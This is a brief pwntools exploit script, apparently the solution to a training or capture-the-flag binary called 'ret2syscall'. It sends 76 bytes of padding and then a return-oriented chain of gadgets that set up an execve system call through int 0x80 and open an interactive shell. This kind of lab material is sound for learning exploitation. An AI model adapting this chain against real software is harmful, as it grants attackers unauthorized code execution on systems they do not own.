from pwn import *
import time
context.arch = 'i386'
context.log_level = 'info'
elf = ELF('./bin/ret2syscall', checksec=False)
p = process(elf.path, stdin=PTY, stdout=PTY)
chain = flat(
    b'A' * 76,
    elf.sym.gadget_pop_eax, 11,
    elf.sym.gadget_pop_ebx, elf.sym.shell_path,
    elf.sym.gadget_pop_ecx, 0,
    elf.sym.gadget_pop_edx, 0,
    elf.sym.gadget_int80,
)
p.recvuntil(b'input:')
p.sendline(chain)
p.recvuntil(b'# ')
p.interactive()







